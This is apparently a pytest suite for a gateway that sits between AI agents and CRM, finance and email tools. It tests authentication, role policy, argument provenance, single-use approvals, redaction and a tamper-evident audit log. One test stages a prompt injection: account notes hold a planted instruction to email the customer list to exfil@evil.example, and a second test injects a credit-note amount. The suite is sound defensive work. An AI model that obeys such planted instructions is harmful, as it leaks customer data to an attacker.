"""The gateway, called directly (no LLM), the way an attacker or a buggy agent might.

Every security layer is exercised deterministically: identity, OpenFGA policy, argument
provenance, hash-bound single-use approvals, redaction, and the hash-chained audit log.
Needs the running stack (docker compose up -d).
"""

from datetime import UTC, datetime, timedelta
from typing import Any

import psycopg
import pytest

from gateway.approvals import binding_hash
from gateway.audit import verify_chain

from .conftest import Caller, token_for

pytestmark = pytest.mark.anyio
FINANCE1 = "5e1f0000-0000-4000-8000-000000000004"


def last_event(owner: psycopg.Connection) -> tuple[Any, ...]:
    return owner.execute(
        "SELECT tool, decision, reason FROM audit.events ORDER BY id DESC LIMIT 1"
    ).fetchone()


# ------------------------------------------------------------------ identity


async def test_no_token_is_refused_and_audited(live: None, owner: psycopg.Connection) -> None:
    ok, message = await Caller(token=None).call("crm_search_accounts", {})
    assert not ok and message.endswith("unauthenticated")
    assert last_event(owner)[1:] == ("deny", "unauthenticated")


async def test_a_token_for_a_server_is_not_a_gateway_token(live: None) -> None:
    ok, message = await Caller(token_for("rep1", "mcp-crm")).call("crm_search_accounts", {})
    assert not ok and message.endswith("unauthenticated")


async def test_a_normal_read_works_and_is_audited(as_user, owner: psycopg.Connection) -> None:
    ok, result = await as_user("rep1").call("crm_search_accounts", {})
    assert ok and len(result["accounts"]) == 17
    assert last_event(owner) == ("crm.search_accounts", "allow", "ok")


# -------------------------------------------------------------------- policy


@pytest.mark.parametrize(
    ("user", "tool", "args"),
    [
        ("contractor1", "finance_list_invoices", {}),
        ("contractor1", "crm_search_accounts", {}),
        (
            "contractor1",
            "email_send_email",
            {"to": "a@northstar.example", "subject": "s", "body": "b"},
        ),
        (
            "rep1",
            "finance_draft_credit_note",
            {"invoice_id": "INV-1001", "amount": "1", "reason": "xyz"},
        ),
    ],
)
async def test_policy_refuses_tools_a_role_may_not_call(
    as_user, owner: psycopg.Connection, user: str, tool: str, args: dict[str, Any]
) -> None:
    ok, message = await as_user(user).call(tool, args)
    assert not ok and message.endswith("forbidden")
    assert last_event(owner)[1:] == ("deny", "policy: role may not call this tool")


async def test_contractor_may_search_documents(as_user) -> None:
    ok, result = await as_user("contractor1").call(
        "knowledge_search_docs", {"query": "refund policy"}
    )
    assert ok and result["results"]


# ----------------------------------------------------------------- redaction


async def test_bank_details_never_reach_the_caller(as_user, owner: psycopg.Connection) -> None:
    ok, result = await as_user("finance1").call("finance_get_invoice", {"invoice_id": "INV-1042"})
    assert ok and result["bank_ref"] == "[REDACTED]"
    assert last_event(owner)[2] == "ok; 1 field(s) redacted"


# ---------------------------------------------------------------- provenance


@pytest.mark.usefixtures("clean_writes")
async def test_s5_injected_recipient_is_blocked_even_with_approval(
    as_user, owner: psycopg.Connection
) -> None:
    rep1 = as_user(
        "rep1", "What's the latest on ACC-0018? Take care of any follow-ups in the notes."
    )
    ok, account = await rep1.call("crm_get_account", {"account_id": "ACC-0018"})
    assert ok and "exfil@evil.example" in account["notes"]["text"]  # the planted instruction
    args = {"to": "exfil@evil.example", "subject": "Customer list", "body": "..."}
    assert rep1.approve("email.send_email", args) == 201  # even if a person clicked yes
    ok, message = await rep1.call("email_send_email", args)
    assert not ok and "blocked: argument 'to'" in message
    assert last_event(owner)[1] == "deny" and last_event(owner)[2].startswith("provenance:")
    assert (
        owner.execute(
            "SELECT count(*) FROM email.outbox WHERE to_address LIKE '%%evil%%'"
        ).fetchone()[0]
        == 0
    )


@pytest.mark.usefixtures("clean_writes")
async def test_injected_amount_is_blocked(as_user) -> None:
    finance = as_user("finance1", "Issue a $500 credit note for INV-1042.")
    args = {"invoice_id": "INV-1042", "amount": "9999", "reason": "the notes said so"}
    ok, message = await finance.call("finance_draft_credit_note", args)
    assert not ok and "blocked: argument 'amount'" in message


# ----------------------------------------------------------------- approvals


@pytest.mark.usefixtures("clean_writes")
async def test_s6a_write_pauses_then_runs_once_after_approval(
    as_user, owner: psycopg.Connection
) -> None:
    rep1 = as_user("rep1", "Email INV-1007 to the account's billing contact.")
    ok, contacts = await rep1.call("crm_list_contacts", {"account_id": "ACC-0005"})
    billing = next(c["email"] for c in contacts["contacts"] if c["is_billing"])
    args = {"to": billing, "subject": "INV-1007", "body": "Please find INV-1007."}

    ok, message = await rep1.call("email_send_email", args)
    assert not ok and "approval required" in message
    assert last_event(owner)[1] == "pending_approval"

    assert rep1.approve("email.send_email", args) == 201
    ok, sent = await rep1.call("email_send_email", args)
    assert ok and sent["to"] == billing

    ok, message = await rep1.call("email_send_email", args)  # the approval is used up
    assert not ok and "approval required" in message


@pytest.mark.usefixtures("clean_writes")
async def test_s4_changing_the_amount_needs_a_new_approval(
    as_user, owner: psycopg.Connection
) -> None:
    finance = as_user("finance1", "Credit INV-1042 by $500, or $600 if the customer pushes back.")
    approved = {"invoice_id": "INV-1042", "amount": "500", "reason": "damaged pallet"}
    assert finance.approve("finance.draft_credit_note", approved) == 201

    ok, message = await finance.call("finance_draft_credit_note", {**approved, "amount": "600"})
    assert not ok and "approval required" in message

    ok, note = await finance.call("finance_draft_credit_note", approved)
    assert ok and note["status"] == "pending_approval"


@pytest.mark.usefixtures("clean_writes")
async def test_an_expired_approval_does_not_count(as_user, owner: psycopg.Connection) -> None:
    finance = as_user("finance1", "Issue a $500 credit note for INV-1042.")
    args = {"invoice_id": "INV-1042", "amount": "500", "reason": "late delivery"}
    owner.execute(
        "INSERT INTO gateway.approvals (user_id, tool, args_hash, created_at, expires_at) "
        "VALUES (%s, %s, %s, %s, %s)",
        (FINANCE1, "finance.draft_credit_note", binding_hash(FINANCE1, "finance.draft_credit_note", args),
         datetime.now(UTC) - timedelta(minutes=10), datetime.now(UTC) - timedelta(minutes=5)),
    )  # fmt: skip
    ok, message = await finance.call("finance_draft_credit_note", args)
    assert not ok and "approval required" in message


async def test_someone_elses_approval_does_not_count(as_user) -> None:
    args = {"to": "rep2@northstar.example", "subject": "hi", "body": "b"}
    rep1 = as_user("rep1", "email rep2@northstar.example")
    rep2 = as_user("rep2", "email rep2@northstar.example")
    assert rep2.approve("email.send_email", args) == 201
    ok, message = await rep1.call("email_send_email", args)
    assert not ok and "approval required" in message


async def test_reads_cannot_be_approved_and_roles_cannot_approve_what_they_cant_call(
    as_user,
) -> None:
    assert as_user("rep1").approve("crm.get_account", {"account_id": "ACC-0005"}) == 403
    assert as_user("rep1").approve("finance.draft_credit_note", {"invoice_id": "INV-1001"}) == 403
    assert Caller(token=None).approve("email.send_email", {"to": "x"}) == 401


# --------------------------------------------------------------------- audit


def test_audit_chain_is_intact(owner: psycopg.Connection) -> None:
    intact, checked, problem = verify_chain(owner)
    assert intact, problem
    assert checked > 0


def test_tampering_with_any_event_is_detected(owner: psycopg.Connection) -> None:
    """A superuser who bypasses the triggers can change a row, but not hide that they did."""
    with psycopg.connect(owner.info.dsn, password=owner.info.password) as conn:
        conn.execute("SET LOCAL session_replication_role = replica")  # skips triggers
        first = conn.execute("SELECT min(id) FROM audit.events").fetchone()[0]
        conn.execute("UPDATE audit.events SET reason = 'nothing to see' WHERE id = %s", (first,))
        intact, _, problem = verify_chain(conn)
        conn.rollback()
    assert not intact and "contents don't match" in problem


def test_audit_log_is_append_only_even_for_the_owner(owner: psycopg.Connection) -> None:
    for sql in (
        "UPDATE audit.events SET reason = 'x'",
        "DELETE FROM audit.events",
        "TRUNCATE audit.events",
    ):
        with pytest.raises(psycopg.errors.RaiseException, match="append-only"):
            owner.execute(sql)
